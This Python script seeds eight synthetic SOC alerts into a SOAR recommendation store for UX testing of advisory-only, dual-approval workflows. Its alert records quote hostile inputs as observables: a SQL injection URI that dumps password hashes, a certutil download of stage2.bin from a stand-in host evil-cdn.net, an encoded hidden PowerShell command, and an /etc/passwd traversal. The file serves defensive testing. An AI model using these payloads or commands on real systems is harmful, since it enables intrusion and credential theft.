"""
scripts/seed_mission4n8_1_synthetic_dataset.py
Controlled UX Acceptance Dataset Generator for Mission 4N.8.1.
Seeds 8 representative synthetic scenarios into the SOAR RecommendationStore:
1. SQL injection detection (SYNTHETIC-SQLI-01)
2. Suspicious outbound connection (SYNTHETIC-C2-02)
3. Unusual process execution (SYNTHETIC-PROC-03)
4. Repeated authentication failures (SYNTHETIC-AUTH-04)
5. Suspicious PowerShell activity (SYNTHETIC-PS-05)
6. Port scanning (SYNTHETIC-SCAN-06)
7. WAF anomaly (SYNTHETIC-WAF-07)
8. Correlated multi-event incident (SYNTHETIC-MULTI-08)

All records are explicitly tagged [SYNTHETIC], retaining executed: false.
"""

from __future__ import annotations

import sys
import os
import json
from datetime import datetime, timezone, timedelta
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from soar.recommendation.store import RecommendationStore


def utc_now_iso(delta_seconds: int = 0) -> str:
    dt = datetime.now(timezone.utc) + timedelta(seconds=delta_seconds)
    return dt.replace(microsecond=0).isoformat().replace("+00:00", "Z")


SYNTHETIC_SCENARIOS = [
    {
        "alert_id": "SYNTHETIC-SQLI-01",
        "title": "[SYNTHETIC] SQL Injection in Product Search URI",
        "severity": "CRITICAL",
        "attack_type": "SQL Injection Incident Triage & Advisory Defense",
        "source": "WAF",
        "status": "NEW",
        "confidence": 0.96,
        "risk_score": 92,
        "asset": "staging-web-srv01.internal",
        "summary": "[SYNTHETIC] High-confidence SQL injection payload detected in HTTP GET /api/v1/search parameter 'query'. Exploit pattern: UNION SELECT user, password_hash FROM app_users--",
        "observables": [
            {"type": "ip", "value": "198.51.100.88", "role": "Source Attacker IP", "ioc": True},
            {"type": "hostname", "value": "staging-web-srv01.internal", "role": "Target Web Host", "ioc": False},
            {"type": "uri", "value": "/api/v1/search?query=1%27%20UNION%20SELECT%20user,password_hash%20FROM%20app_users--", "role": "Exploit Payload URI", "ioc": True},
            {"type": "technique", "value": "T1190", "role": "MITRE Technique (Exploit Public-Facing Application)", "ioc": False},
        ],
        "hybrid_rag": {
            "bm25_score": 12.45,
            "vector_score": 0.88,
            "skg_relationship": "Technique T1190 -[HAS_TACTIC]-> Initial Access (TA0001)",
            "fusion_score": 0.94,
            "citations": [
                {"source": "MITRE ATT&CK Enterprise v14.1", "doc_id": "T1190", "sha256": "8a3f9e..."},
                {"source": "WAF Playbook Library", "doc_id": "WAF-001#trigger_conditions", "sha256": "b3c243..."},
            ],
        },
        "epistemology": {
            "facts": [
                "Received HTTP GET /api/v1/search from IP 198.51.100.88 with HTTP 200 response.",
                "Payload contains SQL syntax tokens: 'UNION', 'SELECT', '--'.",
                "WAF Rule 100201 triggered with high confidence.",
            ],
            "inferences": [
                "The attacker is attempting blind/union database schema discovery.",
                "Public endpoint is vulnerable to unsanitized database querying.",
            ],
            "hypotheses": [
                "Threat actor aims to exfiltrate user authentication credentials and database tables.",
                "Potential automated vulnerability scanner or skilled penetration attempt.",
            ],
            "recommendations": [
                "Apply advisory WAF rule to immediately drop traffic matching UNION SELECT patterns.",
                "Recommend dual-control blocking of source IP 198.51.100.88 at perimeter firewall.",
                "Patch ORM repository to utilize parameterized SQL queries.",
            ],
        },
        "proposed_actions": [
            {
                "action": "BLOCK_IP",
                "target": "198.51.100.88",
                "reason": "[SYNTHETIC] Block persistent SQL injection source IP at edge firewall.",
                "requires_approval": True,
                "risk_level": "RESTRICTED",
                "executed": False,
            }
        ],
        "approval": {
            "approval_id": "appr-syn-sqli-01",
            "action": "BLOCK_IP",
            "target": "198.51.100.88",
            "requested_by": "analyst_l1",
            "status": "PENDING",
            "reason": "[SYNTHETIC] Dual-control containment request for SQLi attacker IP.",
            "risk_score": 92,
            "executed": False,
            "created_at": utc_now_iso(-120),
        },
    },
    {
        "alert_id": "SYNTHETIC-C2-02",
        "title": "[SYNTHETIC] Suspicious Outbound C2 Beaconing over HTTPS",
        "severity": "CRITICAL",
        "attack_type": "Command and Control Beaconing Triage",
        "source": "Suricata",
        "status": "NEW",
        "confidence": 0.94,
        "risk_score": 90,
        "asset": "workstation-hr-04.internal",
        "summary": "[SYNTHETIC] Periodic high-entropy TLS connections to known malicious Cobalt Strike IP 203.0.113.45 every 45 seconds with jitter.",
        "observables": [
            {"type": "ip", "value": "203.0.113.45", "role": "Command & Control IP", "ioc": True},
            {"type": "hostname", "value": "workstation-hr-04.internal", "role": "Infected Endpoint", "ioc": False},
            {"type": "port", "value": "8443", "role": "Destination Port", "ioc": False},
            {"type": "technique", "value": "T1071.001", "role": "MITRE Technique (Web Protocols)", "ioc": False},
        ],
        "hybrid_rag": {
            "bm25_score": 11.2,
            "vector_score": 0.91,
            "skg_relationship": "Technique T1071.001 -[USES_TACTIC]-> Command and Control (TA0011)",
            "fusion_score": 0.92,
            "citations": [
                {"source": "MITRE ATT&CK Enterprise v14.1", "doc_id": "T1071.001", "sha256": "7c12de..."},
            ],
        },
        "epistemology": {
            "facts": [
                "Outbound TLS sessions initiated to 203.0.113.45:8443 at 45s +/- 3s regular intervals.",
                "Destination IP flagged on external threat feeds as active Cobalt Strike Team Server.",
            ],
            "inferences": [
                "Endpoint workstation-hr-04 is actively compromised with beaconing implant.",
            ],
            "hypotheses": [
                "Attacker has interactive remote shell access awaiting operator commands.",
            ],
            "recommendations": [
                "Recommend immediate network isolation of workstation-hr-04 via EDR.",
                "Submit restricted containment request for L2 Four-Eyes authorization.",
            ],
        },
        "proposed_actions": [
            {
                "action": "ISOLATE_HOST",
                "target": "workstation-hr-04.internal",
                "reason": "[SYNTHETIC] Isolate compromised host from internal LAN.",
                "requires_approval": True,
                "risk_level": "RESTRICTED",
                "executed": False,
            }
        ],
        "approval": {
            "approval_id": "appr-syn-c2-02",
            "action": "ISOLATE_HOST",
            "target": "workstation-hr-04.internal",
            "requested_by": "analyst_l1",
            "status": "PENDING",
            "reason": "[SYNTHETIC] Dual-control host quarantine request for C2 beaconing.",
            "risk_score": 90,
            "executed": False,
            "created_at": utc_now_iso(-90),
        },
    },
    {
        "alert_id": "SYNTHETIC-PROC-03",
        "title": "[SYNTHETIC] Unusual LOLBIN Execution via certutil.exe",
        "severity": "HIGH",
        "attack_type": "Suspicious Living-off-the-Land Binary Execution",
        "source": "Wazuh",
        "status": "IN_TRIAGE",
        "confidence": 0.89,
        "risk_score": 78,
        "asset": "staging-app-srv02.internal",
        "summary": "[SYNTHETIC] Process certutil.exe spawned with command-line arguments '-urlcache -split -f http://evil-cdn.net/stage2.bin'.",
        "observables": [
            {"type": "process", "value": "certutil.exe", "role": "Parent Execution Binary", "ioc": True},
            {"type": "uri", "value": "http://evil-cdn.net/stage2.bin", "role": "Remote Download URI", "ioc": True},
            {"type": "technique", "value": "T1105", "role": "Ingress Tool Transfer", "ioc": False},
        ],
        "hybrid_rag": {
            "bm25_score": 9.8,
            "vector_score": 0.85,
            "skg_relationship": "Technique T1105 -[HAS_TACTIC]-> Command and Control",
            "fusion_score": 0.87,
            "citations": [{"source": "Sigma Rule Library", "doc_id": "proc_creation_win_certutil_download", "sha256": "4b91aa..."}],
        },
        "epistemology": {
            "facts": ["certutil.exe invoked with -urlcache and -split flags downloading binary payload."],
            "inferences": ["Adversary using native Windows utility to bypass boundary ingress filters."],
            "hypotheses": ["Secondary stage backdoor download attempted."],
            "recommendations": ["Terminate certutil process tree and inspect temporary downloads folder."],
        },
        "proposed_actions": [],
    },
    {
        "alert_id": "SYNTHETIC-AUTH-04",
        "title": "[SYNTHETIC] Distributed SSH/RDP Brute-Force Authentication Spike",
        "severity": "HIGH",
        "attack_type": "Distributed Authentication Failure Triage",
        "source": "Wazuh",
        "status": "NEW",
        "confidence": 0.91,
        "risk_score": 75,
        "asset": "bastion-gateway.internal",
        "summary": "[SYNTHETIC] 150 failed SSH login attempts detected across 12 distinct external IP addresses within 3 minutes.",
        "observables": [
            {"type": "ip", "value": "198.51.100.12", "role": "Botnet Node 1", "ioc": True},
            {"type": "ip", "value": "198.51.100.15", "role": "Botnet Node 2", "ioc": True},
            {"type": "hostname", "value": "bastion-gateway.internal", "role": "Target SSH Server", "ioc": False},
            {"type": "technique", "value": "T1110.003", "role": "Password Spraying", "ioc": False},
        ],
        "hybrid_rag": {
            "bm25_score": 8.9,
            "vector_score": 0.82,
            "skg_relationship": "Technique T1110 -[HAS_TACTIC]-> Credential Access (TA0006)",
            "fusion_score": 0.84,
            "citations": [{"source": "MITRE ATT&CK Enterprise v14.1", "doc_id": "T1110", "sha256": "92da11..."}],
        },
        "epistemology": {
            "facts": ["150 failed SSH authentication attempts on user 'admin', 'root', 'service'."],
            "inferences": ["Automated dictionary attack distributed across multiple source hosts."],
            "hypotheses": ["Threat actor attempting credential access to establish initial foothold."],
            "recommendations": ["Enforce IP rate-limiting and verify MFA on all bastion accounts."],
        },
        "proposed_actions": [],
    },
    {
        "alert_id": "SYNTHETIC-PS-05",
        "title": "[SYNTHETIC] Encoded PowerShell Command Execution with Network Egress",
        "severity": "HIGH",
        "attack_type": "Suspicious PowerShell Scripting Triage",
        "source": "Wazuh",
        "status": "ESCALATED",
        "confidence": 0.93,
        "risk_score": 82,
        "asset": "finance-pc-02.internal",
        "summary": "[SYNTHETIC] powershell.exe spawned with base64 encoded payload: -nop -w hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQA...",
        "observables": [
            {"type": "process", "value": "powershell.exe", "role": "Interpreter", "ioc": True},
            {"type": "technique", "value": "T1059.001", "role": "PowerShell Execution", "ioc": False},
            {"type": "technique", "value": "T1027", "role": "Obfuscated Files or Information", "ioc": False},
        ],
        "hybrid_rag": {
            "bm25_score": 10.5,
            "vector_score": 0.87,
            "skg_relationship": "Technique T1059.001 -[HAS_TACTIC]-> Execution (TA0002)",
            "fusion_score": 0.89,
            "citations": [{"source": "Sigma Rule Library", "doc_id": "powershell_encoded_command", "sha256": "81f2bb..."}],
        },
        "epistemology": {
            "facts": ["Encoded PowerShell process spawned by Word document winword.exe."],
            "inferences": ["Malicious macro execution leading to in-memory payload staging."],
            "hypotheses": ["Phishing lure successfully executed by workstation user."],
            "recommendations": ["Isolate finance-pc-02 and revoke active Office 365 tokens."],
        },
        "proposed_actions": [],
    },
    {
        "alert_id": "SYNTHETIC-SCAN-06",
        "title": "[SYNTHETIC] Internal Network Port Scanning Activity",
        "severity": "MEDIUM",
        "attack_type": "Network Reconnaissance Triage",
        "source": "Suricata",
        "status": "NEW",
        "confidence": 0.85,
        "risk_score": 62,
        "asset": "dev-box-09.internal",
        "summary": "[SYNTHETIC] Host 10.0.4.15 performed rapid SYN scans across internal /24 subnet targeting ports 22, 80, 443, 3389, 445.",
        "observables": [
            {"type": "ip", "value": "10.0.4.15", "role": "Scanner Host IP", "ioc": True},
            {"type": "technique", "value": "T1046", "role": "Network Service Discovery", "ioc": False},
        ],
        "hybrid_rag": {
            "bm25_score": 7.4,
            "vector_score": 0.79,
            "skg_relationship": "Technique T1046 -[HAS_TACTIC]-> Discovery (TA0007)",
            "fusion_score": 0.80,
            "citations": [{"source": "MITRE ATT&CK Enterprise v14.1", "doc_id": "T1046", "sha256": "19bfa2..."}],
        },
        "epistemology": {
            "facts": ["SYN packets to 254 internal IP addresses across ports 22, 80, 443, 3389."],
            "inferences": ["Internal host attempting lateral discovery or unauthorized network audit."],
            "hypotheses": ["Compromised developer machine used for internal lateral reconnaissance."],
            "recommendations": ["Contact system owner on dev-box-09 to verify authorized scanning activity."],
        },
        "proposed_actions": [],
    },
    {
        "alert_id": "SYNTHETIC-WAF-07",
        "title": "[SYNTHETIC] WAF Anomaly: Path Traversal & Header Manipulation",
        "severity": "MEDIUM",
        "attack_type": "Web Application Path Traversal Defense",
        "source": "WAF",
        "status": "CLOSED",
        "confidence": 0.87,
        "risk_score": 58,
        "asset": "staging-web-srv01.internal",
        "summary": "[SYNTHETIC] HTTP request with path traversal sequence: GET /download?file=../../../../etc/passwd.",
        "observables": [
            {"type": "ip", "value": "198.51.100.99", "role": "Scanner IP", "ioc": True},
            {"type": "uri", "value": "/download?file=../../../../etc/passwd", "role": "Traversal Path", "ioc": True},
            {"type": "technique", "value": "T1083", "role": "File and Directory Discovery", "ioc": False},
        ],
        "hybrid_rag": {
            "bm25_score": 8.1,
            "vector_score": 0.81,
            "skg_relationship": "Technique T1083 -[HAS_TACTIC]-> Discovery",
            "fusion_score": 0.82,
            "citations": [{"source": "WAF Playbook Library", "doc_id": "WAF-003", "sha256": "33ac12..."}],
        },
        "epistemology": {
            "facts": ["Blocked HTTP 403 request containing directory traversal sequence."],
            "inferences": ["Standard reconnaissance probe successfully mitigated by WAF baseline."],
            "hypotheses": ["Automated scanner testing generic web vulnerability paths."],
            "recommendations": ["Verify WAF drop action logged and no sensitive file leaked."],
        },
        "proposed_actions": [],
    },
    {
        "alert_id": "SYNTHETIC-MULTI-08",
        "title": "[SYNTHETIC] Correlated Multi-Stage Intrusion (SQLi → Webshell → Auth Dump)",
        "severity": "CRITICAL",
        "attack_type": "Multi-Stage Attack Chain Correlation",
        "source": "Wazuh",
        "status": "IN_TRIAGE",
        "confidence": 0.98,
        "risk_score": 96,
        "asset": "production-db-srv01.internal",
        "summary": "[SYNTHETIC] Cross-layer attack chain: Initial SQL injection on web tier correlated with web-shell creation and subsequent Mimikatz execution on domain controller.",
        "observables": [
            {"type": "ip", "value": "198.51.100.88", "role": "External Attacker IP", "ioc": True},
            {"type": "file", "value": "c:\\inetpub\\wwwroot\\shell.aspx", "role": "Dropped Webshell", "ioc": True},
            {"type": "process", "value": "mimikatz.exe", "role": "Credential Dumper", "ioc": True},
            {"type": "technique", "value": "T1505.003", "role": "Web Shell", "ioc": False},
            {"type": "technique", "value": "T1003", "role": "OS Credential Dumping", "ioc": False},
        ],
        "hybrid_rag": {
            "bm25_score": 14.1,
            "vector_score": 0.95,
            "skg_relationship": "Attack Chain: T1190 -> T1505.003 -> T1003 (Initial Access to Credential Access)",
            "fusion_score": 0.97,
            "citations": [
                {"source": "MITRE ATT&CK Enterprise v14.1", "doc_id": "T1505.003", "sha256": "ff31ba..."},
                {"source": "MITRE ATT&CK Enterprise v14.1", "doc_id": "T1003", "sha256": "dd88cc..."},
            ],
        },
        "epistemology": {
            "facts": [
                "Correlation ID trace-multi-08 chained 3 alerts within 12 minutes.",
                "Webshell file created in web directory following successful HTTP 500 exploit.",
                "LSASS memory read operation detected by EDR rule 100301.",
            ],
            "inferences": [
                "Advanced threat actor established persistence and harvested domain credentials.",
            ],
            "hypotheses": [
                "Full domain compromise in progress; active ransomware staging probable.",
            ],
            "recommendations": [
                "Initiate Tier 2 Major Incident response workflow immediately.",
                "Request emergency domain-wide credential reset and network segmentation.",
            ],
        },
        "proposed_actions": [
            {
                "action": "ISOLATE_HOST",
                "target": "production-db-srv01.internal",
                "reason": "[SYNTHETIC] Emergency host containment for active domain compromise.",
                "requires_approval": True,
                "risk_level": "RESTRICTED",
                "executed": False,
            }
        ],
        "approval": {
            "approval_id": "appr-syn-multi-08",
            "action": "ISOLATE_HOST",
            "target": "production-db-srv01.internal",
            "requested_by": "analyst_l1",
            "status": "PENDING",
            "reason": "[SYNTHETIC] Host isolation pending L2 dual-control approval.",
            "risk_score": 96,
            "executed": False,
            "created_at": utc_now_iso(-30),
        },
    },
]


def seed_synthetic_dataset():
    print("=" * 80)
    print("SEEDING CONTROLLED UX ACCEPTANCE DATASET (MISSION 4N.8.1)")
    print("=" * 80)

    store = RecommendationStore()
    seeded_count = 0

    for item in SYNTHETIC_SCENARIOS:
        rec_id = f"rec-{item['alert_id'].lower()}"
        alert_id = item["alert_id"]
        now_str = utc_now_iso()

        # Build pipeline stages with linear execution timestamps
        pipeline_stages = {
            "RECEIVED": {"status": "COMPLETED", "timestamp": utc_now_iso(-180)},
            "NORMALIZED": {"status": "COMPLETED", "timestamp": utc_now_iso(-160)},
            "ENRICHED": {"status": "COMPLETED", "timestamp": utc_now_iso(-140)},
            "RETRIEVED": {"status": "COMPLETED", "timestamp": utc_now_iso(-120)},
            "INVESTIGATING": {"status": "COMPLETED", "timestamp": utc_now_iso(-90)},
            "ANALYZED": {"status": "COMPLETED", "timestamp": utc_now_iso(-60)},
            "RECOMMENDATION_CREATED": {"status": "COMPLETED", "timestamp": utc_now_iso(-30)},
            "COMPLETED": {"status": "COMPLETED" if item["status"] == "CLOSED" else "IN_PROGRESS", "timestamp": now_str},
        }

        # Build recommendation dict
        rec_data = {
            "recommendation_id": rec_id,
            "correlation_id": f"trace-{alert_id.lower()}-77ae12",
            "alert_id": alert_id,
            "fingerprint": f"fp-{alert_id.lower()}-99281a",
            "source": item["source"],
            "source_mode": "SYNTHETIC",
            "dataset_id": "mission-4n8-1-ux-acceptance",
            "domain": "security_operations",
            "attack_type": item["attack_type"],
            "severity": item["severity"],
            "confidence": item["confidence"],
            "risk_score": item["risk_score"],
            "summary": item["summary"],
            "evidence": item.get("observables", []),
            "knowledge_references": item.get("hybrid_rag", {}).get("citations", []),
            "recommended_playbook": "WAF-001" if "SQL" in item["title"] else "AUTH-001",
            "rag_mode": "hybrid_lexical_vector_graph",
            "ai_mode": "grounded_epistemology_v4.8.1",
            "hybrid_rag": item.get("hybrid_rag", {}),
            "playbook_recommendation": {
                "playbook_id": "WAF-001" if "SQL" in item["title"] else "AUTH-001",
                "status": "RECOMMENDED",
                "classification": "RESTRICTED" if item.get("proposed_actions") else "STANDARD",
            },
            "analysis": item.get("epistemology", {}),
            "operational_graph": {
                "nodes": [
                    {"id": item["asset"], "label": "Host", "type": "asset"},
                    {"id": item["alert_id"], "label": "Alert", "type": "alert"},
                ],
                "edges": [
                    {"source": item["alert_id"], "target": item["asset"], "relationship": "TARGETS"},
                ],
            },
            "extracted_entities": item.get("observables", []),
            "pipeline_stages": pipeline_stages,
            "audit_trail": [
                {"timestamp": utc_now_iso(-180), "action": "INGEST_SYNTHETIC_EVENT", "actor": "UX_HARNESS"},
                {"timestamp": utc_now_iso(-60), "action": "AI_ANALYSIS_COMPLETE", "actor": "AI_ANALYST_v4.8.1"},
            ],
            "proposed_actions": item.get("proposed_actions", []),
            "execution_mode": "advisory_only",
            "status": item["status"],
            "analyst_review": {
                "reviewed_by": "analyst_l1" if item["status"] != "NEW" else None,
                "reviewed_at": utc_now_iso(-45) if item["status"] != "NEW" else None,
                "approval": item.get("approval"),
                "case_file": {
                    "case_id": f"CASE-{alert_id}",
                    "title": item["title"],
                    "severity": item["severity"],
                    "status": "OPEN" if item["status"] != "CLOSED" else "RESOLVED",
                    "owner": "SOC Analyst L1",
                },
            },
            "source_alert": {
                "alert_id": alert_id,
                "title": item["title"],
                "ip": item["observables"][0]["value"] if item["observables"] else "127.0.0.1",
                "timestamp": utc_now_iso(-200),
            },
            "created_at": utc_now_iso(-200),
            "updated_at": now_str,
        }

        # Store in RecommendationStore
        try:
            store.save_recommendation(rec_data)
            seeded_count += 1
            print(f"  + Seeded: {alert_id:<20} | {item['severity']:<8} | {item['title'][:45]}...")
        except Exception as e:
            print(f"  ! Error seeding {alert_id}: {e}")

    print("-" * 80)
    print(f"Total Synthetic Scenarios Seeded: {seeded_count} / {len(SYNTHETIC_SCENARIOS)}")
    print("=" * 80)
    return seeded_count


if __name__ == "__main__":
    seed_synthetic_dataset()
